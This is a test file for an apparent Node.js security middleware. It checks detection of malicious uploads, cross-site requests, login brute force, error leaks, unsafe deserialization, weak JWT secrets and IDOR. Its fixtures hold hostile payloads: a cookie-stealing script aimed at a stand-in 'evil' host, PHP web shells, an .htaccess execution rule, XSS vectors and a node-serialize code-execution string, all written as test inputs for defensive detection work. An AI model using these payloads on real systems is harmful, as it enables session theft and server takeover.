'use strict';
// The checks ported from the Python library after the first release: IDOR, login brute force, error
// leaks, risky settings, unsafe deserialization, weak password hashing, JWT misuse, malicious uploads
// and cross-site requests. Cases mirror the Python tests (test_idor, test_response_checks, test_unsafe,
// test_v09). Every payload is inert: nothing is executed, written outside a temp folder, or sent out.
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const crypto = require('node:crypto');
const vm = require('node:vm');
const wiqa = require('..');
const { checkUpload } = require('../lib/upload');
const crossSite = require('../lib/cross-site');
const responseChecks = require('../lib/response');
const unsafe = require('../lib/guards/unsafe');
const idor = require('../lib/idor');
const { RequestInputs, run } = require('../lib/context');

const quiet = { warn() {}, error() {} };
const JPEG = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0x10]), Buffer.from('JFIF\0'), Buffer.alloc(10_000, 7), Buffer.from([0xff, 0xd9])]);
const PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(5_000, 3)]);
const PDF = Buffer.from('%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF');
const PLAIN_SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><circle r="4"/></svg>');
const STRONG = 'k'.repeat(48);
const file = (filename, content, contentType = '') => ({ field: 'file', filename, contentType, head: Buffer.from(content) });

// ---------- uploads ----------

test('uploads: ordinary files pass, Arabic names included', () => {
  for (const [name, content, type] of [
    ['photo.jpg', JPEG, 'image/jpeg'], ['صورة.png', PNG, 'image/png'], ['renamed.jpg', PNG, 'image/jpeg'],
    ['invoice.pdf', PDF, 'application/pdf'], ['logo.svg', PLAIN_SVG, 'image/svg+xml'],
    ['notes.txt', 'ملاحظات: الطلب رقم 5 <مهم>', 'text/plain'], ['data.csv', 'name,price\nmilk,20\n', 'text/csv'],
    ['report.docx', Buffer.concat([Buffer.from('PK\x03\x04'), Buffer.alloc(3000, 1)]), 'application/vnd.openxmlformats'],
    ['index.html', '<html><body><h1>hello</h1></body></html>', 'text/html'],
    ['tool.exe', Buffer.from([0x4d, 0x5a, 0x90, 0]), 'application/octet-stream'],
  ]) assert.equal(checkUpload(file(name, content, type)), null, name);
});

test('uploads: disguised pages, active SVG/HTML, server scripts and server config are caught', () => {
  for (const [name, content, type, detail] of [
    ['avatar.jpg', "<html><script>fetch('//evil/'+document.cookie)</script></html>", 'image/jpeg', 'disguised'],
    ['avatar.png', '<!DOCTYPE html><img src=x onerror=alert(1)>', 'image/png', 'disguised'],
    ['shell.php.jpg', Buffer.concat([JPEG.subarray(0, 20), Buffer.from("<?php system($_GET['c']); ?>"), JPEG.subarray(20)]), 'image/jpeg', 'disguised'],
    ['cv.pdf', Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]), 'application/pdf', 'disguised'],
    ['logo.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', 'image/svg+xml', 'active-svg'],
    ['logo.svg', '<svg><script>alert(1)</script></svg>', '', 'active-svg'],
    ['page.html', '<html><script>steal()</script></html>', 'text/html', 'active-html'],
    ['cmd.php', "<?php echo shell_exec($_GET['x']); ?>", 'application/x-php', 'server-script'],
    ['.htaccess', 'AddType application/x-httpd-php .jpg', 'text/plain', 'server-config'],
  ]) assert.equal(checkUpload(file(name, content, type))?.detail, detail, name);
});

// ---------- cross-site requests ----------

const BROWSER = { cookie: 'session=abc', host: 'shop.example.com' };
const NONE = new Set();

test('cross-site: a forged browser request is recognised', () => {
  assert.equal(crossSite.check('POST', { ...BROWSER, 'sec-fetch-site': 'cross-site' }, NONE).detail, 'cross-site');
  assert.equal(crossSite.check('DELETE', { ...BROWSER, origin: 'https://evil.net' }, NONE).detail, 'foreign-origin');
});

test('cross-site: integrations, same-site, token auth, null origins and old browsers are never judged', () => {
  for (const [method, headers] of [
    ['GET', { ...BROWSER, 'sec-fetch-site': 'cross-site' }],
    ['POST', { ...BROWSER, 'sec-fetch-site': 'same-origin' }],
    ['POST', { ...BROWSER, 'sec-fetch-site': 'same-site' }],
    ['POST', { ...BROWSER, origin: 'https://admin.example.com', host: 'api.example.com' }],
    ['POST', { host: 'shop.example.com', 'content-type': 'application/json' }],
    ['POST', { host: 'shop.example.com', origin: 'https://partner.io' }],
    ['POST', { ...BROWSER, 'sec-fetch-site': 'cross-site', authorization: 'Bearer t' }],
    ['POST', { ...BROWSER, origin: 'null' }],
    ['POST', BROWSER],
  ]) assert.equal(crossSite.check(method, headers, NONE), null, JSON.stringify(headers));
  const trusted = crossSite.normalizeOrigins(['https://accept.paymob.com', 'secure.fawry.com']);
  assert.equal(crossSite.check('POST', { ...BROWSER, 'sec-fetch-site': 'cross-site', origin: 'https://accept.paymob.com' }, trusted), null);
  assert.throws(() => new wiqa.Engine({ crossSite: 'yes', logger: quiet }), /crossSite/);
});

// ---------- response checks ----------

test('login attempts need a password-like field; the account is read from the usual names', () => {
  assert.equal(responseChecks.isLoginAttempt({ email: 'a@b.c', password: 'x' }), true);
  assert.equal(responseChecks.isLoginAttempt({ token: 'expired' }), false);
  assert.equal(responseChecks.isLoginAttempt({}, [['otp', '1234']]), true);
  assert.equal(responseChecks.isLoginAttempt({ newPassword: '' }), false);
  assert.deepEqual(responseChecks.loginAccounts({ Email: ' Ali@Example.com ', password: 'x' }), ['ali@example.com']);
  assert.deepEqual(responseChecks.loginAccounts({ email: 'a', user: { login: 'b' }, password: 'x' }), ['a', 'b']);
});

test('leak detail: Node stack frames and database errors, not plain messages', () => {
  assert.equal(responseChecks.leakDetail(new Error('boom').stack), 'stack-frame');
  assert.equal(responseChecks.leakDetail(JSON.stringify({ stack: 'Error: x\n    at handler (C:\\app\\routes\\orders.js:42:13)' })), 'stack-frame');
  assert.equal(responseChecks.leakDetail('SequelizeDatabaseError: relation "users" does not exist'), 'database-error');
  assert.equal(responseChecks.leakDetail('error: syntax error at or near "OR"'), 'database-error');
  assert.equal(responseChecks.leakDetail('{"detail":"Internal Server Error"}'), null);
  assert.equal(responseChecks.leakDetail('حصل خطأ، حاول تاني'), null);
  assert.equal(responseChecks.leakDetail('meet me at 10:30 at the cafe'), null);
});

test('header warnings: session cookies without HttpOnly/Secure, CORS * with credentials', () => {
  const warned = responseChecks.headerWarnings([['set-cookie', 'session_id=abc; Path=/']], true).map(([, d]) => d);
  assert.deepEqual(warned.sort(), ['cookie-without-httponly:session_id', 'cookie-without-secure:session_id']);
  assert.deepEqual(responseChecks.headerWarnings([['set-cookie', 'session_id=abc; HttpOnly; Secure; SameSite=Lax']], true), []);
  assert.deepEqual(responseChecks.headerWarnings([['set-cookie', 'theme=dark']], true), []);
  assert.deepEqual(responseChecks.headerWarnings([['set-cookie', 'session_id=; Max-Age=0']], true), []);
  assert.deepEqual(responseChecks.headerWarnings([['access-control-allow-origin', 'https://app.example.com'],
    ['access-control-allow-credentials', 'true']], true), []);
  assert.deepEqual(responseChecks.headerWarnings([['access-control-allow-origin', '*'],
    ['access-control-allow-credentials', 'true']], false).map(([, d]) => d), ['cors-credentials-*']);
});

// ---------- unsafe code paths (checks, no request server) ----------

const inRequest = (values, fn, extra = {}) => {
  const inputs = Object.assign(new RequestInputs('/x'), { strings: values, mode: 'block' }, extra);
  const findings = [];
  const notes = [];
  inputs.report = (f) => findings.push(f);
  inputs.notice = (f) => notes.push(f);
  let error = null;
  try { run(inputs, fn); } catch (e) { error = e; }
  return { findings, notes, error };
};

test('deserialization: user data (plain, base64, hex, cookie) is blocked; the app\'s own data never fires', () => {
  const payload = '_$$ND_FUNC$$_function(){return 1}()';
  const fake = { unserialize: (s) => s };
  unsafe.patchNodeSerialize(fake);
  for (const sent of [payload, Buffer.from(payload).toString('base64'), Buffer.from(payload).toString('hex')]) {
    const r = inRequest([sent], () => fake.unserialize(payload));
    assert.equal(r.error?.name, 'WiqaBlocked', sent);
    assert.equal(r.findings[0].kind, 'unsafe-deserialization');
  }
  const fromCookie = inRequest([], () => fake.unserialize(payload), { cookies: [Buffer.from(payload).toString('base64')] });
  assert.equal(fromCookie.error?.name, 'WiqaBlocked');
  assert.equal(inRequest(['hello'], () => fake.unserialize('{"cached":true}')).error, null);
});

test('js-yaml: load with a JavaScript-capable schema is judged, a safe schema is not', () => {
  const jsSchema = { explicit: [{ tag: 'tag:yaml.org,2002:js/function' }] };
  const safeSchema = { explicit: [] };
  const fakeV3 = { DEFAULT_FULL_SCHEMA: jsSchema, load: (s) => s, loadAll: (s) => s };
  unsafe.patchYaml(fakeV3);
  const text = 'x: !!js/function "function(){}"';
  assert.equal(inRequest([text], () => fakeV3.load(text)).error?.name, 'WiqaBlocked');
  assert.equal(inRequest([text], () => fakeV3.load(text, { schema: safeSchema })).error, null);
  const fakeV4 = { load: (s) => s }; // js-yaml 4: no JavaScript types at all
  unsafe.patchYaml(fakeV4);
  assert.equal(inRequest([text], () => fakeV4.load(text)).error, null);
});

test('vm: running user text as code is blocked; the app\'s own scripts run', () => {
  assert.equal(inRequest(['1 + 1'], () => vm.runInNewContext('1 + 1')).error?.name, 'WiqaBlocked');
  assert.equal(inRequest(['1 + 1'], () => new vm.Script('1 + 1')).error?.name, 'WiqaBlocked');
  let value;
  assert.equal(inRequest(['1 + 1'], () => { value = vm.runInNewContext('2 * 21'); }).error, null);
  assert.equal(value, 42);
});

test('weak hashing: md5/sha1 of the password is noticed, never blocked; sha256, HMAC and long data are not', () => {
  const r = inRequest(['hunter22'], () => {
    crypto.createHash('md5').update('hunter22').digest('hex');
    crypto.createHash('sha1').update(`salt$hunter22`).digest('hex');
  }, { secrets: ['hunter22'] });
  assert.equal(r.error, null);
  assert.deepEqual(r.notes.map((f) => f.detail), ['md5', 'sha1']);
  const clean = inRequest(['hunter22'], () => {
    crypto.createHash('sha256').update('hunter22').digest('hex');
    crypto.createHmac('md5', 'k').update('hunter22').digest('hex');
    crypto.createHash('sha1').update(`<html>${'x'.repeat(500)}hunter22`).digest('base64'); // an ETag
    crypto.createHash('md5').update('other text').digest('hex');
  }, { secrets: ['hunter22'] });
  assert.deepEqual(clean.notes, []);
});

test('JWT: weak or well-known secrets and "none" are noticed; strong secrets and RS256 are not', () => {
  assert.equal(unsafe.checkJwtKey('secret', 'HS256')[0].detail, 'well-known-secret');
  assert.equal(unsafe.checkJwtKey('x'.repeat(20), 'HS256')[0].detail, 'short-secret');
  assert.deepEqual(unsafe.checkJwtKey(STRONG, 'HS256'), []);
  assert.deepEqual(unsafe.checkJwtKey('-----BEGIN PRIVATE KEY-----', 'RS256'), []);
  assert.equal(unsafe.checkJwtVerify(STRONG, { algorithms: ['HS256', 'none'] })[0].detail, 'alg-none-allowed');
  assert.deepEqual(unsafe.checkJwtVerify(STRONG, { algorithms: ['HS256'] }), []);
  const jwt = require('jsonwebtoken'); // the real package, hooked at install
  const r = inRequest([], () => {
    const token = jwt.sign({ sub: 1 }, 'changeme');
    jwt.verify(token, 'changeme', { algorithms: ['HS256'] });
    jwt.sign({ sub: 1 }, STRONG);
  });
  assert.deepEqual([...new Set(r.notes.map((f) => f.detail))], ['well-known-secret']);
});

// ---------- one app, mounted on each framework ----------

class Orders { // stands in for a MongoDB collection; patched like the driver's Collection
  constructor() {
    this.collectionName = 'orders';
    this.docs = new Map([['1050', 'ali'], ['1051', 'ali'], ['1052', 'ali'], ['2001', 'sara'], ['2002', 'sara'], ['3001', 'mona']]
      .map(([id, owner]) => [id, { _id: id, ownerId: owner, public: id === '3001' }]));
  }
  async findOne(filter) {
    if (filter.ownerId !== undefined) return [...this.docs.values()].find((d) => d._id === filter._id && d.ownerId === filter.ownerId) || null;
    return this.docs.get(String(filter._id)) || null;
  }
  async deleteOne(filter) { return { deletedCount: this.docs.delete(String(filter._id)) ? 1 : 0 }; }
}
wiqa.patchCollectionClass(Orders);

function makeRoutes() {
  const orders = new Orders();
  const routes = {
    'POST /login': (_q, body) => (body.password === 'right' ? [200, { ok: true }] : [401, { detail: 'wrong email or password' }]),
    'POST /form': () => [400, { detail: 'check the form' }],
    'GET /me': () => [401, { detail: 'token expired' }],
    'GET /crash': () => [500, { error: 'db down', stack: new Error('db down').stack }],
    'GET /clean-error': () => [503, { detail: 'try again later' }],
    'GET /cookie': () => [200, { ok: true }, { 'set-cookie': 'session_id=abc; Path=/' }],
    'GET /cors': () => [200, { ok: true }, { 'access-control-allow-origin': '*', 'access-control-allow-credentials': 'true' }],
    'POST /transfer': () => [200, { ok: true }],
    'GET /order': async (q) => [200, { order: await orders.findOne({ _id: q.id }) }],
    'GET /my-order': async (q, _b, user) => [200, { order: await orders.findOne({ _id: q.id, ownerId: user }) }],
    'POST /order/delete': async (_q, body) => [200, await orders.deleteOne({ _id: body.orderId })],
    'POST /signup': (_q, body) => [200, { digest: crypto.createHash('md5').update(body.password).digest('hex') }],
  };
  return { routes, orders };
}

async function respond(routes, method, path, query, body, headers) {
  const user = headers['x-user'];
  if (user) wiqa.setUser(user, { admin: user === 'admin' });
  const route = routes[`${method} ${path}`];
  if (!route) return [404, { detail: 'not found' }];
  return route(query, body || {}, user);
}

const listen = (server) => new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server)));
const handleOf = (server, close) => ({ url: `http://127.0.0.1:${server.address().port}`, close: close || (() => new Promise((r) => { server.closeAllConnections?.(); server.close(r); })) });

const STARTERS = {
  async express(options, routes) {
    const express = require('express');
    const multer = require('multer');
    const a = express();
    a.use(express.json());
    a.use(wiqa.express(options));
    a.post('/avatar', multer({ storage: multer.memoryStorage() }).single('file'), (req, res) => res.json({ saved: req.file.originalname }));
    a.use(async (req, res) => {
      const [status, body, headers = {}] = await respond(routes, req.method, req.path, req.query, req.body, req.headers);
      res.status(status).set(headers).json(body);
    });
    return handleOf(await listen(http.createServer(a)));
  },
  async fastify(options, routes) {
    const f = require('fastify')({ logger: false });
    await f.register(wiqa.fastify(options));
    f.all('/*', async (req, reply) => {
      const [status, body, headers = {}] = await respond(routes, req.method, req.url.split('?')[0], req.query, req.body, req.headers);
      reply.code(status).headers(headers).send(body);
    });
    await f.listen({ port: 0, host: '127.0.0.1' });
    return handleOf(f.server, () => f.close());
  },
  async koa(options, routes) {
    const Koa = require('koa');
    const { bodyParser } = require('@koa/bodyparser');
    const k = new Koa();
    k.silent = true;
    k.use(bodyParser());
    k.use(wiqa.koa(options));
    k.use(async (ctx) => {
      const [status, body, headers = {}] = await respond(routes, ctx.method, ctx.path, ctx.query, ctx.request.body, ctx.headers);
      ctx.status = status;
      ctx.set(headers);
      ctx.body = body;
    });
    return handleOf(await listen(http.createServer(k.callback())));
  },
  async hono(options, routes) {
    const { Hono } = require('hono');
    const { serve } = require('@hono/node-server');
    const h = new Hono();
    h.use(wiqa.hono(options));
    h.post('/avatar', async (c) => c.json({ saved: (await c.req.formData()).get('file').name }));
    h.all('*', async (c) => {
      const body = c.req.header('content-type')?.includes('json') ? await c.req.json() : {};
      const headers = Object.fromEntries(Object.entries(c.req.header()));
      const [status, payload, extra = {}] = await respond(routes, c.req.method, c.req.path, c.req.query(), body, headers);
      return c.json(payload, status, extra);
    });
    const server = await new Promise((resolve) => { const s = serve({ fetch: h.fetch, port: 0, hostname: '127.0.0.1' }, () => resolve(s)); });
    return handleOf(server);
  },
  async fetch(options, routes) {
    const { serve } = require('@hono/node-server');
    const handler = wiqa.fetch(async (request) => {
      const url = new URL(request.url);
      if (url.pathname === '/avatar') return Response.json({ saved: (await request.formData()).get('file').name });
      const body = request.headers.get('content-type')?.includes('json') ? await request.json() : {};
      const headers = Object.fromEntries(request.headers);
      const [status, payload, extra = {}] = await respond(routes, request.method, url.pathname, Object.fromEntries(url.searchParams), body, headers);
      return Response.json(payload, { status, headers: extra });
    }, options);
    const server = await new Promise((resolve) => { const s = serve({ fetch: handler, port: 0, hostname: '127.0.0.1' }, () => resolve(s)); });
    return handleOf(server);
  },
};

async function withApp(name, options, fn) {
  const findings = [];
  const { routes, orders } = makeRoutes();
  // a public client address (loopback is never locked or banned), as the Python tests use a peer
  const app = await STARTERS[name]({ logger: quiet, onFinding: (f) => findings.push(f), clientIpHeader: 'x-forwarded-for', ...options }, routes);
  const call = (method, path, { json, headers = {}, form } = {}) => fetch(app.url + path, {
    method,
    headers: { 'x-forwarded-for': '203.0.113.7', ...(json ? { 'content-type': 'application/json' } : {}), ...headers },
    body: json ? JSON.stringify(json) : form,
  });
  try { await fn({ call, findings, orders }); } finally { await app.close(); }
}

const BAD = { email: 'ali@example.com', password: 'wrong' };
const GOOD = { email: 'ali@example.com', password: 'right' };

for (const name of Object.keys(STARTERS)) {
  test(`${name}: repeated failed logins lock that login for that address, other pages keep working`, async () => {
    await withApp(name, { mode: 'block', loginLimit: 3 }, async ({ call, findings }) => {
      for (let i = 0; i < 3; i += 1) assert.equal((await call('POST', '/login', { json: BAD })).status, 401);
      const locked = await call('POST', '/login', { json: GOOD });
      assert.equal(locked.status, 429);
      assert.equal((await locked.json()).error, 'login_locked_by_wiqa');
      assert.ok(Number(locked.headers.get('retry-after')) > 0);
      assert.equal((await call('POST', '/transfer', { json: {} })).status, 200);
      assert.deepEqual(findings.map((f) => f.kind), ['brute-force']);
    });
  });

  test(`${name}: typos then success reset the count; expired tokens never count`, async () => {
    await withApp(name, { mode: 'block', loginLimit: 3 }, async ({ call }) => {
      for (let round = 0; round < 3; round += 1) {
        for (let i = 0; i < 2; i += 1) assert.equal((await call('POST', '/login', { json: BAD })).status, 401);
        assert.equal((await call('POST', '/login', { json: GOOD })).status, 200);
      }
      for (let i = 0; i < 10; i += 1) assert.equal((await call('GET', '/me')).status, 401);
      assert.equal((await call('POST', '/login', { json: GOOD })).status, 200);
    });
  });

  test(`${name}: guesses sent at once, to other spellings of the page or next to made-up accounts do not slip by`, async () => {
    await withApp(name, { mode: 'block', loginLimit: 3 }, async ({ call }) => {
      const sent = await Promise.all(Array.from({ length: 12 }, () => call('POST', '/login', { json: BAD })));
      assert.equal(sent.filter((r) => r.status === 401).length, 3);
      for (const path of ['/login?x=1', '/%6Cogin', '/login/', '/LOGIN']) {
        assert.equal((await call('POST', path, { json: BAD })).status, 429, path);
      }
      assert.equal((await call('POST', '/login', { json: { ...BAD, username: 'someone-new' } })).status, 429);
      assert.equal((await call('POST', '/login', { json: { email: 'sara@example.com', password: 'right' } })).status, 200);
    });
  });

  test(`${name}: a form sent again with the same password is no new guess, another password or code is`, async () => {
    const signUp = { email: 'mona@example.com', password: 'Long-pass 1', phone: '1' };
    const tries = async (options, count, bodyOf) => {
      const statuses = [];
      await withApp(name, { mode: 'block', loginLimit: 3, ...options }, async ({ call }) => {
        for (let i = 0; i < count; i += 1) statuses.push((await call('POST', '/form', { json: bodyOf(i) })).status);
      });
      return statuses.filter((status) => status === 400).length;
    };
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, phone: `0100123${1000 + i}` })), 8, 'the phone is being corrected');
    assert.equal(await tries({}, 20, (i) => ({ ...signUp, phone: `0100123${1000 + i}` })), 12, 'the address still has its limit');
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, password: `guess ${i}` })), 3);
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, code: `x${i}` })), 3, 'a second step');
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, step: 1000 + i })), 3, 'a second step under another name');
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, postalCode: `${11000 + i}` })), 8, 'the postal code is being corrected');
    assert.equal(await tries({}, 8, (i) => ({ ...signUp, phone_code: 1000 + i })), 3, 'a code sent to the phone');
    assert.equal(await tries({}, 20, (i) => ({ ...signUp, email: `u${i}@example.com` })), 12, 'one password on many accounts');
    assert.equal(await tries({ paths: { '/form': ['brute-force'] } }, 20, (i) => ({ ...signUp, password: `weak ${i}` })), 20);
  });

  test(`${name}: leaky 5xx pages are replaced in block mode, clean ones pass`, async () => {
    await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
      const leaky = await call('GET', '/crash');
      const leakyBody = await leaky.json();
      assert.equal(leaky.status, 500);
      assert.equal(leakyBody.error, 'server_error');
      assert.equal(leakyBody.reference.length, 8);
      assert.ok(!JSON.stringify(leakyBody).includes('checks.test.js'));
      const clean = await call('GET', '/clean-error');
      assert.equal(clean.status, 503);
      assert.deepEqual(await clean.json(), { detail: 'try again later' });
      assert.deepEqual(findings.map((f) => [f.kind, f.detail]), [['error-leak', 'stack-frame']]);
    });
  });

  test(`${name}: monitor mode only logs the leak; hideErrors: false keeps the page`, async () => {
    await withApp(name, { mode: 'monitor' }, async ({ call, findings }) => {
      assert.ok((await (await call('GET', '/crash')).text()).includes('checks.test.js'));
      assert.deepEqual(findings.map((f) => f.kind), ['error-leak']);
    });
    await withApp(name, { mode: 'block', hideErrors: false }, async ({ call }) => {
      assert.ok((await (await call('GET', '/crash')).text()).includes('checks.test.js'));
    });
  });

  test(`${name}: risky cookies and CORS are warned once per process`, async () => {
    await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
      for (let i = 0; i < 3; i += 1) assert.equal((await call('GET', '/cookie', { headers: { 'x-forwarded-proto': 'https' } })).status, 200);
      assert.equal((await call('GET', '/cors')).status, 200);
      assert.deepEqual(findings.filter((f) => f.kind === 'misconfig').map((f) => f.detail).sort(),
        ['cookie-without-httponly:session_id', 'cookie-without-secure:session_id', 'cors-credentials-*']);
    });
  });

  test(`${name}: cross-site requests are logged by default and blocked when asked`, async () => {
    const forged = { cookie: 'session=abc', 'sec-fetch-site': 'cross-site', origin: 'https://evil.net' };
    await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
      assert.equal((await call('POST', '/transfer', { json: {}, headers: forged })).status, 200);
      assert.deepEqual(findings.map((f) => f.kind), ['cross-site-request']);
    });
    await withApp(name, { mode: 'block', crossSite: 'block', trustedOrigins: ['https://accept.paymob.com'] }, async ({ call }) => {
      assert.equal((await call('POST', '/transfer', { json: {}, headers: forged })).status, 403);
      const paymob = { ...forged, origin: 'https://accept.paymob.com' };
      assert.equal((await call('POST', '/transfer', { json: {}, headers: paymob })).status, 200);
      assert.equal((await call('POST', '/transfer', { json: {}, headers: { cookie: 'session=abc', 'sec-fetch-site': 'same-origin' } })).status, 200);
    });
  });

  test(`${name}: IDOR — your own sequential ids pass, someone else's record is blocked`, async () => {
    wiqa.ownedBy('orders', 'ownerId', { sharedIf: (doc) => doc.public });
    try {
      await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
        for (const id of ['1050', '1051', '1052']) assert.equal((await call('GET', `/order?id=${id}`, { headers: { 'x-user': 'ali' } })).status, 200);
        assert.equal((await call('GET', '/order?id=3001', { headers: { 'x-user': 'ali' } })).status, 200); // shared
        assert.equal((await call('GET', '/order?id=2001')).status, 200); // anonymous endpoint: not judged
        assert.equal((await call('GET', '/order?id=2001', { headers: { 'x-user': 'admin' } })).status, 200);
        assert.equal((await call('GET', '/my-order?id=2001', { headers: { 'x-user': 'ali' } })).status, 200); // scoped query
        assert.deepEqual(findings, []);
        const other = await call('GET', '/order?id=2001', { headers: { 'x-user': 'ali' } });
        assert.equal(other.status, 403);
        assert.equal((await other.json()).kind, 'idor');
      });
    } finally { wiqa.clearOwnershipRules(); }
  });

  test(`${name}: IDOR — deleting someone else's record is stopped before it runs; walking others' ids gets banned`, async () => {
    wiqa.ownedBy('orders', 'ownerId');
    try {
      await withApp(name, { mode: 'block' }, async ({ call, orders }) => {
        assert.equal((await call('POST', '/order/delete', { json: { orderId: '2002' }, headers: { 'x-user': 'ali' } })).status, 403);
        assert.ok(orders.docs.has('2002'));
        assert.equal((await call('POST', '/order/delete', { json: { orderId: '1052' }, headers: { 'x-user': 'ali' } })).status, 200);
        assert.ok(!orders.docs.has('1052'));
      });
      await withApp(name, { mode: 'block', banAfter: 2 }, async ({ call }) => {
        for (const id of ['2001', '2002']) assert.equal((await call('GET', `/order?id=${id}`, { headers: { 'x-user': 'ali' } })).status, 403);
        const banned = await call('GET', '/order?id=1050', { headers: { 'x-user': 'ali' } });
        assert.equal((await banned.json()).error, 'banned_by_wiqa');
      });
    } finally { wiqa.clearOwnershipRules(); }
  });

  test(`${name}: md5 of the password is noticed once and never blocks`, async () => {
    await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
      for (let i = 0; i < 2; i += 1) assert.equal((await call('POST', '/signup', { json: { email: 'a@b.c', password: 'hunter22' } })).status, 200);
      assert.deepEqual(findings.map((f) => [f.kind, f.detail]), [['weak-password-hash', 'md5']]);
    });
  });
}

for (const name of ['express', 'hono', 'fetch']) {
  test(`${name}: uploads — a real photo is saved, a disguised page is blocked`, async () => {
    await withApp(name, { mode: 'block' }, async ({ call, findings }) => {
      const form = (filename, content, type) => {
        const data = new FormData();
        data.append('file', new Blob([content], { type }), filename);
        return data;
      };
      const ok = await call('POST', '/avatar', { form: form('photo.jpg', JPEG, 'image/jpeg') });
      assert.equal(ok.status, 200);
      assert.deepEqual(await ok.json(), { saved: 'photo.jpg' });
      const bad = await call('POST', '/avatar', { form: form('avatar.jpg', '<html><script>steal()</script></html>', 'image/jpeg') });
      assert.equal(bad.status, 403);
      assert.deepEqual(findings.map((f) => [f.kind, f.detail]), [['malicious-upload', 'disguised']]);
    });
  });
}

test('IDOR monitor rule: logged, never blocked, even in block mode', async () => {
  wiqa.ownedBy('orders', 'ownerId', { monitor: true });
  try {
    await withApp('express', { mode: 'block' }, async ({ call, findings }) => {
      assert.equal((await call('GET', '/order?id=2001', { headers: { 'x-user': 'ali' } })).status, 200);
      assert.deepEqual(findings.map((f) => f.kind), ['idor']);
    });
  } finally { wiqa.clearOwnershipRules(); }
});

test('IDOR: a record the user did not name is not judged; $and and $eq filters are read', () => {
  const inputs = Object.assign(new RequestInputs('/x'), { userSet: true, owners: new Set(['ali']), idValues: new Set(['2001']) });
  const rule = { field: 'ownerId', sharedIf: null, monitor: false };
  assert.equal(idor.checkRecord(rule, 'sara', {}, true, inputs, 'mongo.orders.findOne').length, 1);
  assert.equal(idor.checkRecord(rule, 'sara', {}, false, inputs, 'mongo.orders.findOne').length, 0);
  assert.deepEqual(idor.filterFields({ $and: [{ _id: { $eq: '1' } }, { ownerId: 'ali' }] }), [['_id', '1'], ['ownerId', 'ali']]);
});

test('Sequelize-style models: afterFind records owned by someone else are caught', () => {
  const hooks = [];
  const Order = Object.assign(function Order() {}, {
    primaryKeyAttribute: 'id', getTableName: () => 'orders', addHook: (_n, _k, fn) => hooks.push(fn),
  });
  wiqa.ownedBy(Order, 'userId');
  const record = { id: 7, userId: 9, get(k) { return this[k]; } };
  const inputs = Object.assign(new RequestInputs('/orders/7'), { mode: 'block', userSet: true, owners: new Set(['5']), idValues: new Set(['7']) });
  const seen = [];
  inputs.report = (f) => seen.push(f);
  assert.throws(() => run(inputs, () => hooks[0]([record])), /blocked by wiqa: idor at sql.orders/);
  assert.equal(seen[0].kind, 'idor');
});

test('explain covers every new kind', () => {
  for (const kind of ['idor', 'brute-force', 'error-leak', 'misconfig', 'unsafe-deserialization', 'weak-password-hash',
    'jwt-misuse', 'malicious-upload', 'cross-site-request']) {
    const text = wiqa.explain({ kind, location: 'x', detail: 'd' });
    assert.ok(text.ar && text.en && text.fix_ar && text.ar !== kind, kind);
  }
});

test('express + multer on disk: a blocked file is removed from the upload folder, a good one stays', async () => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const express = require('express');
  const multer = require('multer');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wiqa-up-'));
  const findings = [];
  const a = express();
  a.use(wiqa.express({ mode: 'block', logger: quiet, onFinding: (f) => findings.push(f) }));
  a.post('/avatar', multer({ dest: dir }).single('file'), (req, res) => res.json({ saved: true }));
  const app = handleOf(await listen(http.createServer(a)));
  try {
    const send = (name, content) => {
      const form = new FormData();
      form.append('file', new Blob([content], { type: 'image/png' }), name);
      return fetch(`${app.url}/avatar`, { method: 'POST', body: form });
    };
    assert.equal((await send('logo.png', PNG)).status, 200);
    assert.equal((await send('logo.png', '<svg onload=alert(1)><script>x</script></svg>')).status, 403);
    assert.equal(fs.readdirSync(dir).length, 1);
    assert.deepEqual(findings.map((f) => f.kind), ['malicious-upload']);
  } finally {
    await app.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
